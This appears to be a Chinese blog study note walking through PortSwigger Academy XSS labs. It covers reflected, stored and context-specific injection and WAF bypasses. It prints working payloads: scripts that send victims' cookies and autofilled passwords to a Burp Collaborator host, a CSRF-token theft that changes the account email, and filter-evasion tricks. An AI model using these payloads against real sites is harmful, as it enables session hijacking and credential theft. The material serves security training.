---
title: XSS
date: 2026-12-24
---
# XSS（跨站脚本攻击）

## 什么是XSS
跨站脚本攻击（XSS）是一种网络安全漏洞，它能让攻击者干扰用户与存在漏洞的应用程序之间的交互。这类漏洞可以绕过同源策略，而该策略原本用于隔离不同网站。跨站脚本漏洞通常能让攻击者冒充受害者用户，执行该用户能执行的任何操作，并访问该用户的任何数据。如果受害用户在产品内拥有较高的访问权限，攻击者就可能完全控制该产品的全部功能和所有数据。

## XSS 是如何工作的
跨站脚本攻击通过操纵存在漏洞的网站，让网站向用户返回恶意的 JavaScript，从而达到攻击目的。恶意代码一旦在受害者的浏览器中执行，攻击者就可能完全破坏受害者与该应用的交互。

## XSS的概念验证
你可以注入一个载荷，让浏览器执行任意 JavaScript，以此确认大多数 XSS 漏洞。长期以来，用 `alert()` 函数来达成这个目的是常见做法，因为它够短、无害，而且一旦成功调用几乎不可能错过。事实上，在模拟受害者的浏览器里调用 `alert()`，就解决了我们大多数 XSS 实验室的问题。
不幸的是，如果你用 Chrome，会有个小问题。从 92 版起（2021 年 7 月 20 日），跨源 iframe 被禁止调用 `alert()`。由于这类 iframe 常被用来构造更高级的 XSS 攻击，有时你需要改用替代的 PoC 载荷。这种情况下我们推荐 `print()` 函数。如果你对这个变化以及我们推荐它的原因感兴趣，可以看看我们关于这一主题的博客文章。
由于我们实验室里的模拟受害者用的是 Chrome，我们修改了受影响的实验室，使它们用 `print()` 也能通过。我们在说明书的对应位置标明了这一点。

## XSS攻击的类型有哪些？
XSS 攻击主要有三种类型：
- **反射型 XSS**：恶意脚本来自当前 HTTP 请求。
- **存储型 XSS**：恶意脚本来自网站数据库。
- **DOM 型 XSS**：漏洞存在于客户端代码而不是服务器端代码中。

## 反射型XSS
### 什么是反射型xss？
当应用程序接收到 HTTP 请求中的数据，并以不安全的方式把这些数据包含进即时响应里，就会产生反射型跨站脚本（也称 XSS）。
假设一个网站有一个搜索功能，它通过 URL 参数接收用户提供的搜索词：

```
https://insecure-website.com/search?term=gift
```

应用程序在对此 URL 的响应中回显了这个搜索词：

```html
<p>You searched for: gift</p>
```

假设应用程序不对数据做其他处理，攻击者就可以构造如下攻击：

```
https://insecure-website.com/search?term=<script>/*+Bad+stuff+here...+*/</script>
```

此 URL 会生成如下响应：

```html
<p>You searched for: <script>/* Bad stuff here... */</script></p>
```

如果应用程序的其他用户请求攻击者的 URL，那么攻击者提供的脚本将在受害者用户的浏览器中执行，并结合其与应用程序的会话情境。

### 例1：将 XSS 映射到 HTML 上下文中，且未编码
用 `<script>alert(1)</script>` 就过了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_24_1.png)

### 反射型 XSS 攻击的影响
如果攻击者能控制受害者浏览器中执行的脚本，通常就足以完全控制该用户。攻击者可以：
- 在应用中执行该用户能执行的任何操作。
- 查看该用户能查看的任何信息。
- 修改该用户能修改的任何信息。
- 与其他用户交互，包括看起来是受害者本人发起的恶意攻击。
攻击者可以通过多种方式诱导受害者发出自己构造的请求，来实施反射型 XSS 攻击：把链接放在自己控制的网站上，或放在允许用户生成内容的网站上，或者通过电子邮件、推特等消息渠道发送。攻击可以直接针对某个已知用户，也可以是无差别地针对应用的任何用户。
由于这类攻击需要外部传递机制，反射型 XSS 的影响通常小于存储型 XSS；后者的攻击可以完全在受影响的站点内部完成。

## 利用跨站脚本漏洞
传统上，证明发现 XSS 漏洞的方法是调用 `alert()` 函数弹出一个窗口。这并不是因为 XSS 与弹窗有什么关系，只是用来证明你能在某个域上执行任意 JavaScript。你可能会注意到有人使用 `alert(document.domain)`，这是明确表明 JavaScript 运行在哪个域上的方式。
有时你还想更进一步，用一个完整的 PoC 漏洞利用来证明 XSS 漏洞确实存在。本节将讨论利用 XSS 漏洞的三种最流行也最强大的方式。

### 利用 XSS 窃取 Cookie
窃取 cookie 是利用 XSS 的传统手段。大多数 Web 应用程序都用 cookie 处理会话。你可以利用跨站脚本漏洞，把受害者的 cookies 发送到自己的域名，再手动把 cookie 注入浏览器，冒充受害者。
实践中，这种方法有几个明显的局限：
- 受害者可能没有登录。
- 许多应用用 `HttpOnly` 标志让 Cookie 不对 JavaScript 可见。
- 会话可能因其他因素被锁定，比如用户的 IP 地址。
- 会话可能在你劫持它之前就已经超时。


## 例2：利用跨站脚本窃取 Cookie
这题让我们利用 XSS 去获取 Cookie，我们用 BP 的 Collaborator，payload 用
```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_1.png)

然后我们在 Collaborator 的 HTTP 中可以看到用户触发了 XSS payload，将 Cookie 发给了 Collaborator。我们可以在请求包中看到 Cookie

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_2.png)

然后带着 Cookie 访问就可以了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_3.png)

利用跨站脚本捕获密码
如今，许多用户都有密码管理器，会自动填充他们的密码。你可以利用这一点，输入密码，读出自动填充的密码，并将其发送到你自己的域名。这种技术避免了大部分与盗取 Cookie 相关的问题，甚至还能访问受害者重复使用同一密码的所有其他账户。
该技术的主要缺点是，它仅适用于拥有执行密码自动填充功能的密码管理器的用户。（当然，如果用户没有保存密码，你仍然可以通过本地钓鱼攻击尝试获取他们的密码，但这并不完全相同。）

## 例3：利用跨站脚本捕获密码

这题和例2的原理一样，不过 payload 用

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

然后在 Collaborator 获取账号和密码
![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_4.png)

## 利用跨站脚本绕过 CSRF 保护
XSS 使攻击者能够在网站上完成几乎所有合法用户能做的事情。通过在受害者的浏览器中执行任意 JavaScript，XSS 允许你像受害者用户一样执行各种操作。例如，你可以让受害者发送消息、接受好友请求、提交源代码仓库的后门，或者转移一些比特币。
有些网站允许已登录的用户无需重新输入密码即可更改邮箱地址。如果你在这些网站上发现了 XSS 漏洞，就可以利用它来窃取 CSRF 令牌。通过令牌，你可以将受害者的电子邮件地址更改为你控制的邮箱。然后你可以触发密码重置以获取账户访问权限。
这种攻击方式将 XSS（用来窃取 CSRF 令牌）与 CSRF 通常针对的功能结合在一起。传统 CSRF 是一种“单向”漏洞，攻击者可以诱使受害者发送请求但无法看到响应，而 XSS 则支持“双向”通信。这使得攻击者既能发送任意请求，又能读取响应，从而形成一种绕过反 CSRF 防御的混合攻击。
（CSRF 令牌对 XSS 无效，因为 XSS 允许攻击者直接从响应中读取令牌值。）

## 例4：利用 XSS 绕过 CSRF 防御
用以下payload，
```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf='+token+'&email=test@test.com')
};
</script>
```
## 不同情境下的反射 XSS
反射跨站脚本有许多不同的类型。应用响应中所反射数据的位置决定了利用该数据所需的有效载荷类型，也可能影响漏洞的影响。

此外，如果应用程序在提交的数据被反映之前对其进行任何验证或其他处理，这通常会影响所需的 XSS 负载类型。



## 跨站脚本上下文

测反射型 XSS 和存储型 XSS，关键是：

- 找出你的输入被写进响应的哪个位置，以及它落在该位置的哪种 HTML 结构里（标签之间、属性值里、`<script>` 里……）。
- 看服务端对这些字符做了什么处理：是原样输出、编码转义、删改字符，还是直接拦截请求。
- 根据前两步的判断写出能生效的 payload，发出去试，看浏览器是否真的执行
  

## 例5：HTML 上下文中的反射型 XSS，大部分标签和属性被 WAF 屏蔽

该题目要求我们在受害者的浏览器中调用print()函数，所以我们需要先测试哪些标签是WAF没有拦截的

我们在 https://portswigger.net/web-security/cross-site-scripting/cheat-sheet 中获得标签的字典，然后用bp的爆破，测试哪些标签是200的

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_1.png)

测试结果发现 `<body>` 放行（`<xss>` 是自定义标签，黑名单不含任意自定义名也放行，但自定义标签上的onresize不会触发，本题可用的载体只有body）

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_2.png)

然后再获取事件属性的字典，测试哪些事件属性是不拦截的

爆破完后发现普通属性（id、class、style等）大多也不拦截，但不执行JS；事件属性里只有onresize放行，该属性在视口（窗口或iframe）尺寸发生改变的时候会触发，body上的onresize等价于window.onresize

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_3.png)

我们可以测试一下，我们输入一下payload：

```html
<body onresize = print()>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_4.png)

然后我们手动改变窗口的大小就触发print()了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_5.png)

那接下来就要把题目提供的漏洞利用服务器的body替换成我们的payload，payload的思路是在我们的漏洞利用服务器中用 `<iframe>` 嵌入一个url，这个url的内容是刚刚那个修改窗口大小就能触发payload的那个url。然后在 `<iframe>` 中用onload=this.style.width='100px' 自动调整这个视窗的大小来触发onresize，然后在受害者的浏览器中触发了print()了

所以payload是：

```html
<iframe src='https://0adb00e604975adb808a2690009a00a9.web-security-academy.net/?search=<body+onresize+%3D+print%28%29>' onload=this.style.width='100px'>
```

然后点击发给受害者就可以了，受害者会点击我们的url，然后自动触发其中的payload

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_6.png)

我们的搜索内容被原样回显进 `<h1>` 的文本节点，且没有做 HTML 编码，所以 `<body onresize = print()>` 会被浏览器当成起始标签解析。由于页面里已经有一个 body，解析器不会新建元素，而是把这个标签上的 onresize 属性合并到已有的 body 上；body 的 onresize 等价于 window.onresize。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_7.png)

此时处理器只是挂上，还没执行；要等文档视口大小发生变化时才会调用 print()（我们手动或者onload自动调整大小）

## 例6：HTML 上下文中的反射型 XSS，除自定义标签外的所有标签都被 WAF 屏蔽

该题 WAF 拦截了所有标准 HTML 标签，但没有过滤属性，我们可以使用一个自定义的标签例如 `<flag>`

浏览器解析时不校验标签名，未知标签照样当作 HTML 元素解析，属性也照常处理；当属性名是规范定义的事件处理器（如 onfocus）时，浏览器会把它的值编译成事件处理函数挂到元素上，等事件发生才执行。

所以我们使用onfocus，onfocus这个属性会在元素被聚焦的时候触发，所以我们用tabindex=1让这个原本不可聚焦的自定义标签变得可聚焦，用id=x给它一个标识，然后在url末尾加上#x，浏览器加载后会找到id=x的元素并聚焦它，焦点落到这个元素上，就触发我们的payload。

所以我们用：

```html
<flag id=x tabindex=1 onfocus = alert(document.cookie) >
```

这时候我们访问url：

```text
https://0a390059042c14d0803d6cbd002a0032.web-security-academy.net/?search=%3Cflag+id%3Dx+tabindex%3D1+onfocus+%3D+alert%28document.cookie%29+%3E#x
```

就可以触发payload了

然后把漏洞利用服务器的body更换一下：

```html
<script>
location = 'https://0a390059042c14d0803d6cbd002a0032.web-security-academy.net/?search=%3Cflag+id%3Dx+tabindex%3D1+onfocus+%3D+alert%28document.cookie%29+%3E#x'
</script>
```

然后点 Deliver exploit to victim 发给受害者就可以了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_8.png)

## 例 7：带事件处理程序和属性被阻止的反射 XSS

该题禁用了所有 on* 开头的属性，同时对标签做了拦截。目标是让我们在 HTML 里注入一个可点击的元素，并诱导管理员去点击它。payload 里的 Click me 只是点击区的显示文字，叫什么都行，只要看得见、点得中。

用字典爆破探测后，`<svg>`、`<a>`、`<animate>`、`<image>`、`<title>` 这几个标签能通过过滤。注意这只是字典探到的可存活集合，不等于完整白名单；而且状态码 200 只说明没被 WAF 拦，标签是否真的留在页面里还要看回显。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_9.png)

继续测试发现 href= 这个属性同样会被 WAF 拦截（所有 on* 事件属性和 href 属性都被剥掉）。

`<svg>` 是 HTML 里内联 SVG 矢量图形的容器元素，它的常规用法是这样的：

```html
<svg width="100" height="100">
  <circle cx="50" cy="50" r="30" fill="#000000" />
</svg>
```

效果是这样的：

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_10.png)

HTML 解析器读到 `<svg>` 时会从 HTML 解析模式切换到 foreign content 模式，其子树按 SVG 命名空间解析，所以 `<svg>` 内部还能嵌入 `<a>`、`<animate>`、`<text>` 这些 SVG 元素。`<a>` 是锚元素，它有一个 href 属性：

正常用法是这样的：

```html
<a href="https://www.baidu.com">baidu</a>
```

点击 "baidu" 就会访问 `https://www.baidu.com`

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_11.png)

但在该题中 href= 也在黑名单里，而 `<animate>` 可以使用。`<animate>` 的作用是按时间轴改变指定属性的值，所以可以用：

```html
<animate attributeName=href values=javascript:alert(1) />
```

意思是把父元素（这里是 `<a>`）的 href 属性值改成 javascript:alert(1)。

这里的关键是过滤层看不到 href= 这个字符串：href 是 attributeName 的值，不是属性名，等浏览器渲染时属性才被写上去，过滤已经结束了。

javascript: 是导航目标，必须有一次真实点击才会执行，所以还要加一个可见、可点击的文字区域：

```html
<text x="20" y="20">Click me</text>
```

所以 payload 就是：

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x="20" y="20">Click me</text></a></svg>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_12.png)

## 例 8：反射 XSS，允许一定的 SVG 标记

该题仍然用 WAF 拦截了大部分标签，实测能通过的标签是 `<svg>`、`<animateTransform>`、`<image>`、`<title>`，属性方面，事件属性里只剩 onbegin 可用。本次 payload 只用到 `<svg>` 和 `<animateTransform>`。

`<animateTransform>` 是 SVG 的变换动画元素，它支持 begin、onbegin 这些属性。begin 指定动画开始的时刻（相对 SVG 文档时间轴），写 begin="1s" 表示时间轴到 1 秒时动画开始；不写则默认 0s，页面渲染即开始。时间到达 begin 那一刻，动画启动并派发 beginEvent，也就是 onbegin 里的 JS 开始执行。

所以构造简单 payload：

```html
<svg><animateTransform begin="1s" onbegin="alert(1)"></svg>
```

写成 `<svg><animateTransform onbegin="alert(1)"></svg>` 也可以

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_28_13.png)


## HTML 标签属性中的 XSS

当 XSS 上下文落在 HTML 标签的属性值里时，有时你可以终止属性值、关闭标签，再插入一个新标签，例如：

```html
"><script>alert(document.domain)</script>
```

更常见的情况是尖括号被过滤或编码，输入无法脱离所在的标签。但只要你能终止属性值，通常就能再加一个新属性，构造出会执行脚本的上下文，比如事件处理程序，例如：

```html
" autofocus onfocus=alert(document.domain) x="
```

这条 payload 的效果是：引号提前结束原来的属性值；`autofocus` 让元素自动获得焦点，不需要用户交互；`onfocus` 在获得焦点时执行 JavaScript；最后的 `x="` 补一个属性名把引号配平，让剩余标记恢复正常。

一句话记忆：引号逃出属性 -> `autofocus` 自动聚焦 -> `onfocus` 触发 JS -> `x="` 收尾配平。


## 例9：反射型 XSS，注入点在属性中（尖括号被 HTML 编码）

该题目让我们利用 XSS 执行 `alert()`，但它把 `<xxx>` 标签的尖括号全部转义了，常规的 XSS 在这里不管用。不过观察上下文可以发现，我们输入的内容会明文注入 `<input>` 标签里。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_1.png)

可以尝试注入新的属性：用 `"` 把 `value` 属性闭合，然后加 `autofocus`（让页面自动聚焦到输入框），再加 `onfocus`（聚焦时自动触发）。

所以 payload 就是：`" autofocus onfocus="alert(1)`

注入后长这样：

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_2.png)

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_3.png)

另一种可行的 payload 是 `" onmouseover="alert(1)`（要把鼠标移到输入框上才触发，属于有交互的解法）。


## URL 属性中的 XSS（javascript: 伪协议）

有时 XSS 上下文位于某个 HTML 标签的属性值里，而这个属性本身就能承载脚本。这种情况下不需要结束属性值，也能执行 JavaScript。

例如，当输入落在 `<a>` 标签的 `href` 属性中时，可以用 `javascript:` 伪协议来执行脚本：

```html
<a href="javascript:alert(document.domain)">
```

`javascript:` 告诉浏览器：后面不是地址，而是要执行的脚本。所以这里既不用拿引号逃出属性，也不用挂事件属性。


## 例10：存储型 XSS，注入点在 `<a>` 标签的 href 属性里，其中双引号会被 HTML 编码

该题是有一个给博客评论的功能，然后有一个填 url 的功能，填了 url 后，评论区的头像旁就会有个按钮，点击就跳转至指定的 url。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_4.png)

然后观察源码，发现是直接使用了 `<a>` 引入外部 url，里面的 href 属性值是可控的。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_5.png)

那我们把 url 改成 `javascript:alert(document.domain)`，点击这条链接就会弹出弹窗。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_6.png)


## accesskey

有时，网站虽然编码了尖括号，但仍然允许你注入属性。这类注入甚至可以发生在不会自动触发事件的标签中，比如 canonical 标签。这种情况可以借助 Chrome 的 accesskey（访问键）加用户交互来利用。

accesskey 用来给某个元素定义键盘快捷键：accesskey 属性指定一个字母，当它和其他键（各平台不同）组合按下时，就会触发该元素的事件。

下一个实验里，你可以尝试用访问键去利用一个 canonical 标签。

隐藏输入框里的 XSS，可以用 PortSwigger Research 发明的一种技术来利用。


## 例11：规范链接标签中的反射 XSS

该题没有搜索框，博客评论区中 `<>` 会被转义，url 也不能换成 `javascript:alert(1)`，前后端都会校验是否是合法的 url。但观察源码后发现 `<head>` 中的那个 `<link>` 里有 `rel=canonical` 属性，它的 href 值是我们可控的，我们需要把 payload 注入到其中的 href 里。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_7.png)

但是它在 head 中，本身不渲染，所以需要用 `accesskey` 设置一个快捷键，当这个快捷键触发时就会触发 `onclick` 属性。

所以 payload 是这样的：`?'accesskey='x'onclick='alert(1)`

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_8.png)

然后按下 `Alt+Shift+X` 就出现弹窗了。


## 将 XSS 转为 JavaScript

当 XSS 上下文落在响应里已有的 JavaScript 代码中时，会遇到多种情况，需要不同的技术才能利用。

### 一、终止已有脚本

最简单的情况：直接关闭包含这段 JS 的 `<script>` 标签，再引入新的 HTML 标签来触发 JS 执行。

比如 XSS 上下文是这样的：

```html
<script>
...
var input = 'controllable data here';
...
</script>
```

就可以用下面这条 payload 跳出原有 JS，执行自己的代码：

```html
</script><img src=1 onerror=alert(document.domain)>
```

为什么可行：浏览器先做 HTML 解析，识别页面元素（包括 `<script>` 块），之后才做 JavaScript 解析，去理解和执行嵌入的脚本。上面这条 payload 把原脚本弄坏了、字符串没有闭合，但并不妨碍后面的脚本照常解析和执行。


## 例12：反射到 JavaScript 字符串中（单引号和反斜杠被转义）

该题目让我们在搜索框中利用 XSS 来执行 `alert(1)`。

观察源码发现，我们搜索一个内容（例如：TEST），会先通过 GET 传到后端，然后后端将我们搜索的内容拼进 JS 中（`searchTerms = 'TEST'`），再通过响应传给前端；前端收到响应后执行这段脚本，其中的 `document.write` 会把 `<img src="/resources/images/tracker.gif?searchTerms=TEST">` 写进页面，浏览器于是又向后端发送一个请求去加载这张图片——这只是个打点用的统计图，只上报搜索词，真正查叫 TEST 的博客在第一次请求里后端就已经完成了。

源码中的脚本语句长这样：

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_9.png)

一开始的解题思路是用 `'` 把 `<img src="/resources/images/tracker.gif?searchTerms=TEST">` 闭合，再用 `onload` 触发 `alert()`，也就是想把它构造成：

```html
<img src="/resources/images/tracker.gif?searchTerms=TEST" onload="alert(1)">
```

但是 `'` 被转义了，而 `"` 又会被 `encodeURIComponent` 转成 URL 编码，所以这里不能作为注入点。

所以就考虑把 `var searchTerms = 'TEST'` 这行作为注入点，因为 `TEST` 的位置是我们可控的。思路是用 `</script>` 把脚本闭合，再用 `<script>alert(1)</script>` 执行，最后再补一个 `<script>` 把后面残留的代码包住。

所以 payload 就是 `</script><script>alert(1)</script><script>`

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_10.png)


## 从 JavaScript 字符串中跳出

如果 XSS 上下文位于引号字符串字面量内，通常可以跳出字符串，直接执行 JavaScript。关键是必须修复 XSS 上下文后面的脚本，因为那里只要出现语法错误，整个脚本就不会执行。

几种常用的跳出字符串字面量的方法：

```js
'-alert(document.domain)-'
';alert(document.domain)//
```


## 例13：反射到 JavaScript 字符串中（尖括号被 HTML 编码）

该题还是让我们利用 XSS 来触发 `alert()`，但是 `<>` 被转义了，没法用标签；而 `'` 没被转义，可以用 `'` 把它闭合，然后 `;` 结束语句，注入 `alert(1)`，再用 `//` 把后面的内容注释掉。

所以 payload 是：`';alert(1)//`

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_11.png)


## 反斜杠转义

有些程序为了防止你的输入跳出 JavaScript 字符串，会在每个单引号前面加一个反斜杠，把 `'` 变成 `\'` 达到转义的效果。

在 JavaScript 里，一个字符前面加了反斜杠，这个字符就按普通字符处理：`'` 本来是“字符串结束”，`\'` 就只是一个引号字符，不结束字符串了。用这招确实能挡住直接用 `'` 跳出。

但这类防护常犯一个错：忘了处理反斜杠自己。

因为反斜杠也是能被转义的：`\\` 在 JavaScript 里表示“一个真正的反斜杠”。所以只要输入里带一个 `\`，程序又不去管它，它就会和程序加的那个反斜杠配成一对，互相抵消掉，后面的引号又恢复成“字符串结束”了。

举例：输入 `\';alert(1)//`，程序把 `'` 前加 `\` 后变成 `\\';alert(1)//`，其中 `\\` 等于一个反斜杠，`'` 照样结束了字符串，后面的 `alert(1)` 就执行了。

一句话：光转义引号、不转义反斜杠，等于没防——攻击者用自带的反斜杠把程序加的反斜杠中和掉。

例如，假设输入：

```
';alert(document.domain)//
```

转换为：

```
\';alert(document.domain)//
```

你现在可以自带一个反斜杠：

```
\';alert(document.domain)//
```

它被转换为：

```
\\';alert(document.domain)//
```

这里，第一个反斜杠意味着第二个反斜杠是字面解读的，而不是特殊字符。这意味着该引号现在被解释为字符串终止符，因此攻击成功。


## 例14：反射到 JavaScript 字符串中（尖括号和双引号被 HTML 编码，单引号被转义）

这题还是让我们利用 XSS 触发 `alert()`，`<>` 和 `"` 都被 HTML 编码了，`'` 也被加了反斜杠转义，所以我们在 payload 里再自带一个 `\`，让原本转义 `'` 的那个 `\` 被我们的 `\` 转义掉。

所以 payload 就是：`\';alert(1)//`

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_12.png)


## throw 与异常处理程序

有些网站会限制可用的字符，让 XSS 更难利用。这种限制可能来自网站自身，也可能来自部署在网站前面的 WAF；WAF 会在请求到达网站前将其拦下。遇到这种情况，可以试试其他调用函数的方式，以绕过这些限制。

其中一种方法是结合 `throw` 语句和异常处理程序：这样不用括号也能给函数传参。

```js
onerror=alert;throw 1
```

这段代码把 `alert` 函数赋给全局异常处理程序，`throw` 语句再把 `1` 传给它。最终结果是：`alert` 被调用，参数是 `1`。

调用无括号函数还有其他多种方式。

下一个实验中的网站会过滤某些字符；要解决它，你需要用到类似的方法。


## 例15：JavaScript URL 中的反射型 XSS（部分字符被过滤）

该题要求用 XSS 调用 `alert`，且消息里要包含 `1337`。在搜索框、博客评论处都没找到注入点，`<>` 被转义，试 `'` 和 `"` 也没反应。

后来看源码，发现还有一处参数可控。点开一篇博客时 URL 是：

```
<https://0ac3002f04d0c70e823e07e4003f0036.web-security-academy.net/post?postId=3>
```

源码里有个按钮：

```html
<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d3'}).finally(_ => window.location = '/')">Back to Blog</a>
```

URL 解码后：

```html
<a href="javascript:fetch('/analytics', {method:'post',body:'/post?postId=3'}).finally(_ => window.location = '/')">Back to Blog</a>
```

这是返回首页的按钮。它把整个查询串拼进了 `body` 这个字符串里，所以在 `postId=3` 后面追加的 `&参数` 都算我们的输入。一开始的思路是用引号闭合，再注入 `alert(1)`，最后用 `//` 把后面的内容注释掉。

所以一开始的 payload 是：`3'})alert(1)//`

提交后提示 id 不合法，于是改成：`3&'})alert(1)//`

结果发现空格被转成了 `+`，`)` 也被过滤了。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_13.png)

于是改用不带 `()` 的 payload，用 `/**/` 代替空格。思路是：先用 `3&'}` 闭合前面的字符串和对象；再想用 `throw` 来达到“无括号调用 alert”的效果——但 `fetch` 的参数位置只能放表达式，而 `throw` 是语句，所以得把 `throw` 包进函数体里；又因为 `()` 被过滤，零参数的 `()=>{}` 写不出来，只能用单参数的 `x=>{}`。构造出来的函数就是 `x=x=>{throw/**/onerror=alert,1337}`。函数执行时把 `1337` 抛出去，触发 `window.onerror`，而 `onerror` 已经被我们在同一句里换成了 `alert`，所以最终变成了 `alert(1337)`。

函数好了，接下来的问题是调用它，而 `x()` 的括号同样被过滤。所以用类似的方法绕过：`toString=x,window+''`。`window` 是对象，和字符串相加会被强制转成字符串（结果是 `"[object Window]"`），这个类型转换会调用 `window.toString`，而它被我们换成了 `x`，所以最终就是调用了 `x()`。

最后再补一个 `{x:'` 把残留的 `'}` 接上，语句就闭合了。

所以 payload 是：

```
3&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window%2B%27%27,{x:%27
```

（提交后要点击 **Back to Blog** 按钮才会触发）

需要注意的点：`toString` 的 **S** 要大写；`+` 要写成 `%2B`，不然会被当成空格；`=>` 写成 `%3E`、`'` 写成 `%27` 更稳；弹出 `1337` 才算过。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_29_14.png)


## 利用 HTML 编码

### 一、适用场景

当 XSS 上下文是某个带引号标签属性中的某个现有 JavaScript（例如事件处理程序）时，可以使用 HTML 编码来绕过某些输入过滤器。

### 二、原理

浏览器解析完响应中的 HTML 标签和属性后，会在进一步处理标签属性值之前，先对其进行 HTML 解码。

因此，如果服务器端应用程序阻止或净化了成功 XSS 漏洞所需的某些字符，你通常可以通过对这些字符进行 HTML 编码，来绕过输入验证。

### 三、示例

XSS 上下文：

```html
<a href="#" onclick="... var input='controllable data here'; ...">
```

应用程序会阻止或转义单引号字符时，可用以下负载跳出 JavaScript 字符串、执行你自己的脚本：

```
&apos;-alert(document.domain)-&apos;
```

### 四、为什么生效

该序列是一个表示撇号或单引号的 HTML 实体。由于浏览器在解释 JavaScript 之前先用 HTML 解码该属性的值，这些实体被解码为引号，引号成为字符串分隔符，因此攻击成功。

---

## 例16：将 XSS 存储到 onclick 事件中：尖括号和双引号被 HTML 编码，单引号和反斜杠被转义。

这题的 `<>` 被 HTML 编码，所以就要找属性注入点。

在

```html
<a id="author" href="@url:`http://test`" onclick="var tracker={track(){}};tracker.track('@url:`http://test`');">test</a>
```

中发现 `tracker.track('@url:`http://test`')` 这里的 ``@url:`http://test`  是我们可控的。

所以只要将它闭合，就会变成：

```js
tracker.track('@url:`http://test`'-alert(1)-'');
```

然后点击触发就能执行 `alert(1)`。

但是 `'` 被转义了，所以可以使用 HTML 的实体去绕过。

所以 payload 是这样的：

```
&apos;-alert(1)-&apos;
```

用 `-` 是因为需要一个运算符把它连成合法的表达式，用 `+` 一样可以。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_30_1.png)

---

## JavaScript 模板中的 XSS 字面量

模板字面量（template literal）是允许嵌入 JavaScript 表达式的字符串。嵌入的表达式会被求值，通常再与周围的文本拼接起来。

模板字面量用反引号  `  包起来，而不是普通引号；嵌入表达式用 `${...}` 语法标识。

例如，下面的脚本会打印一条包含用户显示名称的欢迎消息：

```js
document.getElementById('message').innerText = `Welcome, ${user.displayName}.`;
```

当 XSS 上下文位于 JavaScript 模板字面量中时，不需要终止这个字面量。你只需用 `${...}` 语法嵌入一个 JavaScript 表达式，该表达式在处理这个字面量时就会被执行。

例如，如果 XSS 上下文如下：

```html
<script>
...
var input = `controllable data here`;
...
</script>
```

那么可以使用以下负载，在不终止模板字面量的情况下执行 JavaScript：

```
${alert(document.domain)}
```

---

## 例17：将 XSS 反射到带有尖括号、单引号、双引号、反斜杠和反勾的模板中，Unicode 跳脱

这题还是让我们触发 `alert()`，在搜索框中搜索 `TEST`，发现我们搜索的值被填入了一段 js 脚本中，且被反引号包裹了。

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_30_2.png)

